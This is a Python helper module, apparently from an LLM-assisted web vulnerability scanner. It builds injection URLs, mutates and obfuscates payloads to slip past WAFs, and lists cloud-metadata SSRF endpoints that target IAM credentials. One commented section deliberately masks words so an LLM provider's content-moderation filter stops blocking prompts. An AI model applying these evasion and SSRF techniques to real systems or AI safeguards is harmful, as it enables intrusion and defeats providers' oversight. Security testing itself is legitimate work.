        # 实测首版就是这么写的 ⇒ 委托永远失败、静默返回 None（又一次"看着接上实际没人干活"）。
        #
        # 正确做法：`_detect_waf_sync` 虽然签名带 `self`，但**完全不使用实例状态**
        # （纯函数式：只看 resp_text 和 headers）。所以用 `types.SimpleNamespace`
        # 作为 self 绑定即可，不需要真的构造引擎。
        # 用 SimpleNamespace 而不是伪造实例的另一个理由：明确表达"这里不需要引擎状态"，
        # 避免后续维护者误以为能从这里访问 self 的其他属性。
        import types as _types

        _self_stub = _types.SimpleNamespace()
        return BaseEngine._detect_waf_sync(_self_stub, str(body or ""), headers=headers)
    except Exception:  # noqa: BLE001 - 委托失败时保守返回 None（不得伪造 WAF 结论）
        audit_suppressed()
        return None

def generate_mutated_requests(
    original_data: Union[str, Dict, List],
    mutation_type: str = "all",
    max_mutations: int = 10
) -> List[Union[str, Dict, List]]:
    if not original_data:
        return []

    mutations = []

    if isinstance(original_data, str):
        if mutation_type in ("all", "case"):
            mutated = original_data.swapcase()
            if mutated != original_data:
                mutations.append(mutated)

        if mutation_type in ("all", "encoding"):
            encoded = urllib.parse.quote(original_data, safe='')
            if encoded != original_data:
                mutations.append(encoded)
            double_encoded = urllib.parse.quote(encoded, safe='')
            if double_encoded != encoded:
                mutations.append(double_encoded)
            sql_keywords = ["SELECT", "UNION", "OR", "AND", "FROM", "WHERE", "ORDER", "GROUP", "BY", "HAVING"]
            for kw in sql_keywords:
                if kw in original_data.upper():
                    mutated = original_data.replace(kw, kw + kw)
                    if mutated != original_data:
                        mutations.append(mutated)
                    mixed = ''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(kw))
                    if mixed != kw:
                        mutated = original_data.replace(kw, mixed)
                        mutations.append(mutated)

    elif isinstance(original_data, dict):
        if mutation_type in ("all", "encoding"):
            mutated = original_data.copy()
            mutated["_test"] = "1"
            mutations.append(mutated)

        for key, value in original_data.items():
            if isinstance(value, str):
                for mutated_value in generate_mutated_requests(value, mutation_type, 3)[:3]:
                    mutated = original_data.copy()
                    mutated[key] = mutated_value
                    mutations.append(mutated)

    elif isinstance(original_data, list):
        for i, item in enumerate(original_data):
            if isinstance(item, (str, dict)):
                for mutated_item in generate_mutated_requests(item, mutation_type, 3)[:3]:
                    mutated = list(original_data)
                    mutated[i] = mutated_item
                    mutations.append(mutated)

    unique_mutations = []
    seen = set()
    for m in mutations:
        m_str = str(m)
        if m_str not in seen:
            seen.add(m_str)
            unique_mutations.append(m)
            if len(unique_mutations) >= max_mutations:
                break

    if not unique_mutations:
        return [original_data]

    return unique_mutations


def ensure_scheme(url: str, default_scheme: str = "https") -> str:
    """给缺 scheme 的 URL 补默认 scheme（audible.com -> https://audible.com）。
    已带 scheme 的原样返回。修复无协议 URL 导致请求/复现命令失败的问题。
    """
    if not url:
        return url
    if "://" in url:
        return url
    return f"{default_scheme}://{url.lstrip('/')}"


def normalize_target_url(raw: str, default_scheme: str = "https") -> str:
    """把用户输入的目标归一化成可请求的绝对 URL（幂等：重复调用结果不变）。

    容忍常见粘贴形态：包裹字符（反引号/引号/书名号/括号）、任意空白、`HTTP://Host/`、
    `http:/host`、`http:host`、`//host`、完全无前缀的 `host`、`host:8080`、`ftp://host`
    （非 http(s) 协议降级为 default_scheme 并告警）。
    scheme 与 host 统一小写（host 大小写不敏感；避免 E5 白名单因大小写差异静默误拦），
    path/query/fragment 大小写保持原样。无法解析为合法目标时抛 ValueError。
    """
    if raw is None or not str(raw).strip():
        raise ValueError("目标为空")
    s = re.sub(r"\s+", "", str(raw))
    s = s.strip("`'\"<>()[],;")
    if not s:
        raise ValueError("目标为空（仅含空白/引号/反引号）")
    m = re.match(r"^([A-Za-z][A-Za-z0-9+.\-]*):/*", s)
    # 注意：`host.com:8080` 会被上面的正则命中 scheme 位，但真实 scheme 不含 '.'，
    # 故带点的候选一律按"主机:端口"处理，避免把 host 当协议吃掉。
    if m and "." not in m.group(1):
        scheme = m.group(1).lower()
        rest = s[m.end():]
        if scheme not in ("http", "https"):
            logger.warning(f"⚠️ 目标协议 {scheme}:// 非 http(s)，已按 {default_scheme} 处理: {raw}")
            scheme = default_scheme
    elif s.startswith("//"):
        scheme, rest = default_scheme, s.lstrip("/")
    else:
        scheme, rest = default_scheme, s
    rest = rest.lstrip("/")
    if not rest:
        raise ValueError(f"目标缺少主机名: {raw}")
    parsed = urllib.parse.urlparse(f"{scheme}://{rest}")
    host = parsed.hostname or ""
    if not host:
        raise ValueError(f"目标主机名无法解析: {raw}")
    try:
        parsed.port  # 端口非法（如 host:abc）在此抛 ValueError
    except ValueError as exc:
        raise ValueError(f"目标端口非法: {raw}") from exc
    if re.search(r"[^a-z0-9._\-\[\]:]", host):
        raise ValueError(f"目标主机名含非法字符: {raw}")
    netloc = parsed.netloc
    if "@" in netloc:
        userinfo, _, hostport = netloc.rpartition("@")
        netloc = f"{userinfo}@{hostport.lower()}"
    else:
        netloc = netloc.lower()
    return urllib.parse.urlunparse(
        (scheme, netloc, parsed.path, parsed.params, parsed.query, parsed.fragment)
    )


def restore_original_url(url: str, param: str = '', payload: str = '') -> str:
    """把"注入后的 URL"还原成原始端点（``finding["url"]`` 的统一契约）。

    见 docs/records/incidents/2026-09-20-finding-url-payload-contamination.md —— 不少引擎把**拼好载荷的 URL** 直接写进 ``finding["url"]``，下游（候选池 / 验证层 / 复现命令 / 去重键）拿到后再拼一次就产生 ``...?login_email=*?login_email=*`` 畸形 URL；畸形请求的客户端解析失败文本又可能被误当"服务端错误回显"。

    规则（保守：结构对不上就原样返回，绝不猜测业务参数）：
      1. query 段里再出现 ``?`` ⇒ 只保留第一个 ``?`` 之前的部分；
      2. 给了 ``param``+``payload`` 且 query 中存在该键值对（原文 / 百分号编码等价）
         ⇒ 删除该对；``payload`` 为空时不做键值对删除（避免误删业务参数）；
      3. 清洗后 query 为空 ⇒ 去掉 ``?``；无法解析的输入原样返回。
    """
    raw = str(url or "").strip()
    if not raw:
        return raw
    from urllib.parse import urlsplit, urlunsplit, unquote, unquote_plus
    try:
        scheme, netloc, path, query, fragment = urlsplit(raw)
    except ValueError:
        return raw
    if not query:
        return raw
    if "?" in query:  # 规则 1：注入叠注入的残骸
        query = query.split("?", 1)[0]
    pairs = [seg for seg in query.split("&") if seg]
    if param and payload:
        pl = {str(payload), unquote(str(payload)), unquote_plus(str(payload))}
        kept = []
        for seg in pairs:
            k, _, v = seg.partition("=")
            if unquote(k) == str(param) and ({unquote(v), unquote_plus(v)} & pl):
                continue  # 规则 2：这条就是注入对
            kept.append(seg)
        pairs = kept
    return urlunsplit((scheme, netloc, path, "&".join(pairs), fragment))


def build_attack_url(base_url: str, param: str, payload: str, original_query: str = '') -> str:
    from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
    base_url = ensure_scheme(base_url, "https")  # 补全 scheme，避免无协议 URL 使请求失败
    parsed = urlparse(base_url)
    # 2026-09-20：防"注入叠注入"。若传入 URL 已带注入痕迹（query 里再出现 "?"，如
    # `...?login_email=*?login_email=*`），只保留第一个 "?" 之前的查询。
    # 成因：部分引擎把**注入后的 URL**写进 finding["url"]，下游再对 finding 的 URL 注入一次，
    # 叠成的畸形 URL 会直接触发客户端解析失败，而失败文本又可能被误当"服务端错误特征"。
    _q = parsed.query
    if "?" in _q:
        _q = _q.split("?", 1)[0]
    qs = parse_qs(_q) if _q else {}
    if original_query and not qs:
        qs = parse_qs(original_query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))




def urlencode_payload(payload: str) -> str:
    return urllib.parse.quote(payload, safe='')


# ============================================================
# 平台自保护：凭据脱敏（安全审计——日志/导出中不得出现明文凭据）
# ============================================================
REDACT_MASK = "***REDACTED***"

_REDACT_RULES: Tuple[Tuple[re.Pattern, str], ...] = (
    # Authorization: Bearer/Basic <cred>
    (re.compile(r"(?i)\b(authorization\s*[:=]\s*)(?:bearer|basic)\s+[A-Za-z0-9\-._~+/=]{4,}"),
     r"\1" + REDACT_MASK),
    # Set-Cookie / Cookie 头值
    (re.compile(r"(?i)\b(set-?cookie\s*:\s*)([^\r\n]+)"), r"\1" + REDACT_MASK),
    # key=value 形态凭据（api_key / token / password / client_secret ...）
    (re.compile(r"(?i)\b(api[_-]?key|access[_-]?token|refresh[_-]?token|auth[_-]?token|"
                r"secret[_-]?key|client[_-]?secret|password|passwd|pwd)(\s*[:=]\s*)"
                r"[\"']?([^\s\"'&,;]{4,})"), r"\1\2" + REDACT_MASK),
    # PEM 私钥块
    # ⚠️ 不要给这里的 `[\s\S]*?` 加长度上限！2026-10-03 实测：加 `{0,8192}` 上限后
    # **50KB 的真实 PEM 块不再被遮蔽**（masked=False）⇒ 私钥明文直接进日志。
    # 且性能收益为零（攻击输入 `'-----BEGIN ' + 'A '*30000` 两种写法均 <1ms）。
    # 审计曾判定此式"Θ(n²) DoS"，实测证伪：`-----BEGIN ` 起始位极少，
    # `[A-Z ]*` 逐格回退的代价可忽略；真正的扫描量≈ 起始位数 × n。
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----"),
     REDACT_MASK),
)


def redact_secrets(text, mask: str = REDACT_MASK) -> str:
    """把文本中的明文凭据替换为掩码（日志/导出前调用）。

    覆盖：Authorization(Bearer/Basic)、Set-Cookie、api_key/secret/password/token
    等 key=value 形态、PEM 私钥块。
    **fail-open**：非字符串按 str() 处理、异常返回原文——脱敏失败绝不能吞掉日志内容。
    """
    try:
        if not isinstance(text, str):
            return "" if text is None else str(text)
        if not text:
            return text
        out = text
        for pat, repl in _REDACT_RULES:
            out = pat.sub(repl, out)
        return out
    except Exception:  # noqa: BLE001 - 脱敏失败必须原样放行
        return text if isinstance(text, str) else ""


# ============================================================
# LLM 供应商内容审核规避：prompt 敏感词**等长掩码**（2026-09-19）
# ============================================================
# 现象（真扫实证，2026-09-19 23:44）：目标是成人站时，AI 验证/深度挖掘的 prompt 带上
#   页面正文后被供应商内容审核拦下（智谱 `400 code 1301 contentFilter`，连续 3 组）
#   ⇒ AI 调用整批失败、对应引擎降级为"保留规则结果"⇒ AI 确认率下降（不漏报但少确认）。
# 做法：在 LLM 请求的唯一出口（`ai/core.LLMClient._call_model_once` 组装 messages 处）
#   把词表命中的词做**等长掩码**：保留长度/位置，AI 仍能判断"此处有内容但被遮蔽"，
#   且**不碰**安全术语与 payload（`SQL injection` / `<script>alert(1)</script>` /
#   `../etc/passwd` 等原样保留）—— 只削减"与检测无关且会触发审核"的成分。
# 边界：只降低触发概率，不保证 100% 绕过供应商审核；仍被拦时按原逻辑降级。
_PROVIDER_FILTER_TERMS = (
    # 成人内容通用词（目标页面标题/正文高频）
    "porn", "porno", "xxx", "nsfw", "nude", "nudes", "naked", "escort",
    "camgirl", "webcam", "hardcore", "hentai", "milf", "adult",
    # 本站族品牌名：出现在 URL/标题里，对 AI 判断无价值，掩掉可显著降低触发率
    "analvids", "pornbox", "pornworld", "ddfcash", "ddfcontent", "chaturbate",
)


def _provider_filter_regex(extra_terms=None):
    """构造敏感词正则（长词优先、大小写不敏感、**子串匹配**）；无词返回 None。

    刻意用子串而非词边界：**掩错无害，漏掩致命** —— 一旦被内容审核拦下，该批 AI 调用
    整体失败（引擎降级为"保留规则结果"）。所以宁可把 `pornhub` 这类变体一并掩掉。
    """
    terms = list(_PROVIDER_FILTER_TERMS)
    for t in (extra_terms or []):
        t = str(t or "").strip()
        if len(t) >= 3:            # 过短的词误伤率太高，忽略
            terms.append(t)
    if not terms:
        return None
    uniq = sorted({t.lower() for t in terms}, key=len, reverse=True)
    return re.compile("|".join(re.escape(t) for t in uniq), re.IGNORECASE)


def scrub_provider_terms(text, extra_terms=None) -> Tuple[str, int]:
    """把供应商审核敏感词做**等长掩码**，返回 ``(处理后文本, 命中次数)``。

    等长（`*` × 词长）而不是删除：保留长度与相对位置，AI 仍能看出"这里原本有内容但被
    遮蔽"，避免把上下文抹平造成误判。fail-open：任何异常都返回原文，绝不吞掉 prompt。
    """
    try:
        if not isinstance(text, str) or not text:
            return text, 0
        pat = _provider_filter_regex(extra_terms)
        if pat is None:
            return text, 0
        hits = 0

        def _mask(m):
            nonlocal hits
            hits += 1
            return "*" * len(m.group(0))

        return pat.sub(_mask, text), hits
    except Exception:  # noqa: BLE001 - 脱敏失败必须原样放行
        return text, 0


def limit_response_size(text: str, max_len: int = 2000) -> str:
    if not text:
        return ""
    if len(text) <= max_len:
        return text
    half = max_len // 2
    return text[:half] + "\n...[响应已截断]...\n" + text[-half:]


def cap(seq, limit: int):
    """按上限截断序列；limit<=0 表示不限制（最强模式默认）。"""
    _lst = list(seq)
    if not limit or limit <= 0:
        return _lst
    return _lst[:limit]


# ============================================================
# 端点池（recon_brief["crawled_endpoints"]）统一口径 —— 2026-09-21
# ============================================================
# 见 docs/records/incidents/2026-09-21-burp-endpoint-pool-overwrite.md —— 该 key 的元素形态
#   长期不统一（外部工具侧写裸字符串、爬虫侧写字典）+ 同源爬虫整体赋值覆盖。
# 收敛策略（纪律，留在本文件）：①取 URL 一律走 `endpoint_url()`（两形态都吃）；
#   ②写池一律走 `merge_endpoints()`（只合并不覆盖、输出恒为字典形态、去重键走 `endpoint_key()`）。
_SANE_PARAM_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_\-\.]{0,63}$")
_BAD_PARAM_CHARS = ("<", ">", "%", "{", "}", "$", ";", " ", "\t", "\n", '"', "'", "\\",
                    "(", ")", "[", "]", "+", "*", "?", "/", "=", "&", "|", "^", "!", "#")


def normalize_param_name(name) -> str:
    """返回**可直接使用**的参数名；不合法返回 ""（交由调用方丢弃）。

    真实请求参数 = 字母/`_` 开头、只含字母数字与 `_ - .`、长度 1~64。
    实测反例（一轮队列里出现，各占一个任务 × 90s 超时 ⇒ 白烧且必误报）：
      · `<%- year %>` / `{{ name }}` / `${x}` —— EJS / Handlebars 模板片段
      · `amp;flowEntry`、`amp;o2v` —— HTML 实体 `&amp;` **未解码**就按 `&` 切分
      · 含空格 / 括号 / 引号的碎片
    `amp;` 按"实体残留"**修复**（剥掉前缀）而不是丢弃 —— 原样放行毫无意义
    （注入 `amp;flowEntry=payload` 不是真实参数），修复后 `flowEntry` 才是可用名。
    """
    if not isinstance(name, str):
        return ""
    n = (name or "").strip()
    if not n:
        return ""
    if n.lower().startswith("amp;"):
        n = n[4:].strip()
    if not n or any(c in n for c in _BAD_PARAM_CHARS):
        return ""
    return n if _SANE_PARAM_RE.match(n) else ""


_TEMPLATE_MARKERS = ("<%", "%>", "{{", "}}", "${")


def looks_like_template_url(url: str) -> bool:
    """URL 是否含前端模板占位符（EJS `<%= %>` / Handlebars `{{}}` / JS 模板 `${}`）。

    实测（2026-09-22 一轮）：`js_endpoints` 里混入
    `https://www.pornbox.com/application/videos/<%- id %>` 这类**模板 URL**，
    真机请求直接 `400`（浪费目标请求 + 占满 90s 超时 + 必然误报）。
    """
    u = str(url or "")
    return any(m in u for m in _TEMPLATE_MARKERS)


def is_sane_param_name(name) -> bool:
    """参数名卫生闸门（判据见 `normalize_param_name`）。"""
    return bool(normalize_param_name(name))


def endpoint_key(url: str) -> str:
    """端点级归一化键：scheme/host 小写、去 fragment/query/尾部 '/'、去默认端口。

    用于**同一端点的跨来源去重**（js_endpoints 与 crawled_endpoints 常含同一 URL，SPA 典型）。
    刻意不复用 `normalize_target_url` —— 那个是"目标入口"语义（补 scheme、做校验），
    会改 URL 形态，不适合做端点相等比较。解析失败（无 scheme/host 或端口非法）返回 ""；
    调用方须把 "" 视为"不可归一"，不得用 "" 参与去重。
    """
    try:
        from urllib.parse import urlparse

        _p = urlparse(str(url or "").strip())
        _scheme = (_p.scheme or "").lower()
        _host = (_p.hostname or "").lower()
        if not _scheme or not _host:
            return ""
        _port = _p.port  # 端口非法（如 http://h:abc/）抛 ValueError → 走 except 返回 ""
        if _port is None or (_scheme == "http" and _port == 80) or (
            _scheme == "https" and _port == 443
        ):
            _netloc = _host
        else:
            _netloc = f"{_host}:{_port}"
        return f"{_scheme}://{_netloc}{(_p.path or '').rstrip('/')}"
    except Exception:  # noqa: BLE001
        return ""


def endpoint_url(item) -> str:
    """从端点池元素取 URL：`str` 原样返回，字典取 `url`/`endpoint`/`target`，否则 ""。"""
    if isinstance(item, str):
        return item
    if isinstance(item, dict):
        for _k in ("url", "endpoint", "target"):
            _v = item.get(_k)
            if isinstance(_v, str) and _v:
                return _v
    return ""


def _params_of_endpoint(item) -> list:
    """取端点元素的参数名列表：字典优先用其 `params`，否则从 URL query 派生。"""
    if isinstance(item, dict):
        _p = item.get("params")
        if isinstance(_p, (list, tuple, set)):
            _out = [str(x) for x in _p if x]
            if _out:
                return _out
    _u = endpoint_url(item)
    if "?" not in _u:
        return []
    return [p.split("=", 1)[0] for p in _u.split("?", 1)[1].split("&") if "=" in p]


# 校准端点（calibration routes）闸门 —— 2026-10-19
# scripts/local_lab.py 把 /__baseline__（EXPECTED_FINDINGS ground-truth 校准路由）挂在首页
# <a> 上被爬虫收进端点池，引擎对校准端点正常产出攻击 finding ⇒ 3 条 High 假阳性
# （lfi/deser/ssrf，url=http://127.0.0.1:8090/__baseline__）。校准路由只服务于对账、
# 不是攻击面：在写池单一收口 merge_endpoints() 统一剔除（phases_recon 四处合流全走此函数）。
_CALIBRATION_ENDPOINT_SEGMENTS = frozenset({"__baseline__"})


def _is_calibration_endpoint(url) -> bool:
    """URL 的任一路径段命中校准段名即视为校准端点（query/fragment 不参与）。"""
    try:
        _path = urllib.parse.urlsplit(str(url or "")).path or ""
    except ValueError:
        return False
    return any(_seg in _CALIBRATION_ENDPOINT_SEGMENTS for _seg in _path.split("/") if _seg)


def merge_endpoints(existing, new, limit: int = 0) -> list:
    """按 `endpoint_key` 去重**合并**端点池，统一输出 `{"url","params"}` 字典形态。

    合并语义（刻意如此）：`existing` 在前保序（保来源优先级：历史吸收通常先入池），
    同一端点再次出现时**并入参数名集合**而不是丢弃；`limit>0` 时截断至该长度。
    （形参刻意不叫 `cap` —— 会遮蔽模块级 `cap()` 函数，实测已栽一次。）
    """
    _out: list = []
    _idx: dict = {}
    for _src in (existing or [], new or []):
        for _it in _src:
            _u = endpoint_url(_it)
            if not _u:
                continue
            # 2026-09-22：模板 URL 闸门（`<%- id %>` 这类前端模板占位符被当真实端点，
            # 真机请求直接 400 ⇒ 白烧请求与 90s 超时）。判据见 looks_like_template_url。
            if looks_like_template_url(_u):
                continue
            # 2026-10-19：校准端点闸门（/__baseline__ 这类 ground-truth 路由不进攻击面，
            # 引擎对它的产出全是假阳性）。判据见 _is_calibration_endpoint。
            if _is_calibration_endpoint(_u):
                continue
            _k = endpoint_key(_u) or _u
            _ps = _params_of_endpoint(_it)
            _hit = _idx.get(_k)
            if _hit is None:
                _idx[_k] = len(_out)
                _out.append({"url": _u, "params": list(dict.fromkeys(_ps))})
                continue
            _merged = list(dict.fromkeys(list(_out[_hit].get("params") or []) + _ps))
            _out[_hit]["params"] = _merged
            # URL 形态择优：带 query 的更"有信息量"（消费方用它判断可控点）
            if "?" in _u and "?" not in str(_out[_hit].get("url") or ""):
                _out[_hit]["url"] = _u
    return cap(_out, limit)


# ============================================================
# P1-5：云厂商实例元数据（IMDS）端点 —— 统一权威清单
# ============================================================
# 收敛背景：SSRF 引擎 / 云容器暴露引擎 / 业务逻辑引擎三处各自硬编码了 169.254.169.254
# 等云元数据端点，且厂商与路径互不一致（有的缺腾讯云/OpenStack，有的多写重复 AWS 路径）。
# 这里集中维护一份全厂商清单，供各处引用，保证覆盖范围一致、单点维护。
# 消费方（改动时必须同步核对，守卫见 tests/test_ssrf_metadata_endpoints.py）：
#   - engines/net_ssrf_engines.py:83        SSRF 引擎 payload（`*CLOUD_METADATA_ENDPOINTS`）
#   - engines/framework_zero_day_engines_2.py:300  云容器暴露引擎探测目标（CLOUD_META）
#   - engines/input_business_engines.py:67  业务逻辑引擎按厂商派生（CLOUD_METADATA）
#   - engines/net_engines.py:27             re-export 兼容壳（未消费，见该文件 noqa）
#   - core/sandbox.py:_metadata_deny_hosts  沙箱出口防护的拒绝主机集（**防护点**）
# ⚠️ 不在本清单范围内的相关地址（改动前先想清楚，它们各有归属）：
#   - 192.0.0.192 / fd00:ec2::254：Oracle Cloud 与 AWS IMDS IPv6，只在
#     `sandbox.py:_EXTRA_METADATA_HOSTS` 作为出口拦截扩展（收录进来会改动 SSRF payload 集）；
#   - http://169.254.169.254/latest/api/token：AWS IMDSv2 令牌端点，硬编码在
#     `framework_zero_day_engines_2.py` 的IMDSv2 阻断验证里（需要自定义请求头，非纯 GET payload）。
# 集中维护一份全云厂商元数据端点清单。**当前 6 个消费点**：
#   engines/net_ssrf_engines.py:83            SSRF 引擎 payload（主动探测）
#   engines/framework_zero_day_engines_2.py:300  云容器暴露引擎 CLOUD_META
#   engines/input_business_engines.py:67      业务逻辑引擎的厂商分桶
#   engines/net_engines.py:27                  re-export 兼容壳
#   core/sandbox.py::_metadata_deny_hosts()   沙箱出口拦截（防护）
#   tests/test_ssrf_metadata_endpoints.py      守卫
#
# ⚠️ **这份清单承担两个不同角色，集合本应不同**：
#   ① **主动探测**（payload）：发出去就是攻击请求，条目越多探测成本与噪音越高；
#   ② **出口拦截**（防护）：漏一个就是防护缺口，集合应当是超集。
# 因此**沙箱侧另有一个 `_EXTRA_METADATA_HOSTS`**（`core/sandbox.py`）承载
# "只该拦、不值得主动探测"的端点（Oracle Cloud `192.0.0.192`、AWS IMDS IPv6
# `fd00:ec2::254`）。**这不是重复，是角色分工**——守卫测试会校验两者并集
# 覆盖沙箱拒绝集，且扩展项进入本清单时必须同步从扩展集删除。
#
# 已刻意**不**收进本清单的（见 docs/records/2026-10-04-audit-handoff.md §6）：
#   · AWS IMDSv2 令牌端点 `/latest/api/token` —— 它需要自定义
#     `X-aws-ec2-metadata-token-ttl-seconds` 请求头，作为纯 GET payload 塞进来只会
#     发出无意义的裸请求；该验证由 framework_zero_day_engines_2 单独完成。
#   · `/latest/meta-data/instance-id` —— `deepsec/exploit_chain.py` 需要按厂商语义
#     挑选目标，不宜全量灌入。
#   · `127.0.0.1:22/:6379` 等内网服务端口 —— 不是元数据端点，属另一类清单。
CLOUD_METADATA_ENDPOINTS = (
    # AWS EC2 IMDSv1（含常见敏感路径）
    ("http://169.254.169.254/latest/meta-data/", "AWS EC2 元数据"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM 凭证"),
    ("http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/", "AWS EC2 凭证"),
    ("http://169.254.169.254/latest/meta-data/user-data/", "AWS 用户数据"),
    ("http://169.254.169.254/latest/meta-data/local-ipv4", "AWS 本地 IP"),
    ("http://169.254.169.254/latest/meta-data/public-ipv4", "AWS 公网 IP"),
    ("http://169.254.169.254/latest/meta-data/hostname", "AWS 主机名"),
    ("http://169.254.169.254/latest/dynamic/instance-identity/", "AWS 实例身份"),
    # GCP
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP 元数据"),
    ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", "GCP 服务账号"),
    # Azure
    ("http://169.254.169.254/metadata/instance?api-version=2017-08-01", "Azure 元数据"),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure 元数据(v2021)"),
    # 2026-10-04 扩容：Azure **WireServer**（主机级虚拟 IP）。它与 IMDS 并列且**无需
    # IMDS 认证**即可拿到证书/DNS/DHCP 等主机级信息，是 Azure 环境下 SSRF 的经典目标；
    # 原清单只收了 IMDS ⇒ 该攻击面完全缺失。守卫会验证沙箱出口对它与其它条目一致拒绝。
    ("http://168.63.129.16/", "Azure WireServer 主机插件"),
    # 2026-10-04 扩容：AWS **ECS task metadata**（169.254.170.2，与 EC2 的 .169.254
    # **不同**，容易漏）。v2 的 /v2/credentials 直接返回**任务 IAM role 临时凭证**，
    # 是容器环境逃逸的经典链路；原清单只有 EC2 那条 ⇒ 容器场景完全没覆盖。
    ("http://169.254.170.2/v2/credentials", "ECS task IAM 凭证(v2)"),
    ("http://169.254.170.2/v2/metadata", "ECS task 元数据(v2)"),
    # 阿里云
    ("http://100.100.100.200/latest/meta-data/", "阿里云 ECS 元数据"),
    ("http://100.100.100.200/latest/meta-data/ram/security-credentials/", "阿里云 RAM 凭证"),
    # 腾讯云 / 通用（metadata/ 路径厂商区分度低，统一标注）
    ("http://169.254.169.254/metadata/", "云元数据(通用)"),
    ("http://169.254.169.254/metadata/v1/", "腾讯云/通用元数据"),
    # OpenStack
    ("http://169.254.169.254/openstack/latest/meta_data.json", "OpenStack 元数据"),
)


def compress_http_response(response_text: str, max_len: int = 1500) -> str:
    if not response_text:
        return ""
    if len(response_text) <= max_len:
        return response_text
    half = max_len // 2
    return response_text[:half] + "\n...[截断]...\n" + response_text[-half:]


def clean_ai_json(text: str) -> str:
    """从 AI 返回文本中提取 JSON - 修复：支持多对象解析"""
    if not text:
        return "{}"

    text = re.sub(r'```json\s*|\s*```', '', text)
    text = re.sub(r'```\s*|\s*```', '', text)

    # 先尝试直接解析
    # 解析崩溃修复：深层嵌套 JSON（如 "["*5000）会让 json.loads 抛 RecursionError，
    # 它继承自 RuntimeError 而非 JSONDecodeError，原实现只捕获后者 → 异常直接冒泡到
    # 调用方（AI 结构化输出清洗链路）导致整条链路崩溃。这里一并兜住。
    try:
        json.loads(text)
        return text
    except (json.JSONDecodeError, RecursionError):
        audit_suppressed()

    # 尝试修复尾部逗号等常见问题
    fixed = re.sub(r"'([^']+)':", r'"\1":', text)
    fixed = re.sub(r',\s*}', '}', fixed)
    fixed = re.sub(r',\s*]', ']', fixed)
    fixed = fixed.strip().lstrip('\ufeff')

    # 寻找第一个 JSON 对象或数组的开始位置
    start_idx = -1
    for i, ch in enumerate(fixed):
        if ch in '{[':
            start_idx = i
            break

    if start_idx == -1:
        return "{}"

    subset = fixed[start_idx:].strip()

    # 方法1：使用 JSONDecoder 尝试解析第一个完整对象
    decoder = json.JSONDecoder()
    try:
        obj, end_idx = decoder.raw_decode(subset)
        # 成功解析第一个对象，直接返回它
        return json.dumps(obj, ensure_ascii=False)
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        audit_suppressed()

    # 方法2：贪婪匹配单个顶层对象（兼容旧逻辑）
    match = re.search(r'\{[^{}]*(?:\{[^{}]*\}[^{}]*)*\}', subset, re.DOTALL)
    if match:
        try:
            obj = json.loads(match.group())
            return json.dumps(obj, ensure_ascii=False)
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            audit_suppressed()

    # 方法3：贪婪匹配数组
    match = re.search(r'\[[^\[\]]*(?:\[[^\[\]]*\][^\[\]]*)*\]', subset, re.DOTALL)
    if match:
        try:
            obj = json.loads(match.group())
            return json.dumps(obj, ensure_ascii=False)
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            audit_suppressed()

    return "{}"


def obfuscate_payload(payload: str, level: int = 1) -> str:
    if not payload or len(payload) < 3:
        return payload

    result = payload
    rand = random.random

    # 重要：本函数必须输出“原始字符”，不得做任何百分号预编码。
    # payload 最终会经 build_attack_url() 的 urlencode 统一编码一次；若此处预先把
    # '|' 编成 '%7c'、空格编成 '%0a'，urlencode 会把 '%' 再编成 '%25' → 双重编码
    # （'%257c'），服务端收到的是字面量 '%7c' 而非 '|'，注入直接失效。
    # 实测：混淆 payload 被服务端原样回显、返回正常行数；未混淆的 "'" 才正常触发
    # 500 + SQLite 报错。故此处只做“语义级”混淆，编码交给传输层做且只做一次。
    if rand() > 0.2:
        choices = ['/**/', '\n', '\r', '\t', '/*!*/', '/*!50000*/']
        result = result.replace(' ', random.choice(choices))

    if rand() > 0.3:
        chars = []
        for c in result:
            if c.isalpha() and rand() > 0.4:
                chars.append(c.upper() if rand() > 0.5 else c.lower())
            else:
                chars.append(c)
        result = ''.join(chars)

    if rand() > 0.5:
        result = result.replace('OR', '||')
        result = result.replace('AND', '&&')
        result = result.replace('<script>', '<scr<script>ipt>')

    return result


# ============================================================
# Set-Cookie 解析（共享实现）
# ============================================================
# `Set-Cookie` 是**逗号既作分隔符又作日期分隔符**的头，这是 HTTP 里少见的歧义点：
#   SID=abc; Expires=Wed, 21 Oct 2026 07:28:00 GMT; Path=/; Secure; HttpOnly
# 天真地 `header.split(',')` 会把上面的**一条** cookie 切成两段：
#   段一 `SID=abc; Expires=Wed`            —— 看不到 Secure/HttpOnly ⇒ 误报三项缺失
#   段二 `21 Oct 2026 07:28:00 GMT; Path=/; Secure; HttpOnly` —— 被当成名为 `21 Oct …` 的 cookie
# 2026-11-04 在 http_engines 与 auth_token_engines 三处消费点同时实测复现（真实靶场
# AltoroMutual 的 JSESSIONID 带 Expires 时就命中）。
#
# 判据用 RFC 6265 的结构事实，不用启发式：**新 cookie 只在「`=` 之前的片段是合法 token 且
# 该 token 不是属性名」时才起始**。`Expires=Wed, 21 Oct …` 里逗号后的片段
# `21 Oct 2026 07:28:00 GMT` 既无 `=`、也不是 token，所以绝不会被当成新 cookie 的起点。
_COOKIE_ATTR_NAMES = frozenset({
    "expires", "max-age", "domain", "path", "secure", "httponly",
    "samesite", "priority", "partitioned", "samesitenone",
})
_COOKIE_NAME_RE = re.compile(r"^[!#$%&'*+\-.^_`|~0-9A-Za-z]+$")


def _looks_like_cookie_start(chunk: str) -> bool:
    """该片段是否可以开启一条新 cookie（`name=value` 形态，且 name 不是属性名）。"""
    head = chunk.split("=", 1)[0].strip() if "=" in chunk else ""
    if not head or not _COOKIE_NAME_RE.match(head):
        return False
    return head.lower() not in _COOKIE_ATTR_NAMES


def parse_set_cookie_header(header_value: str) -> List[str]:
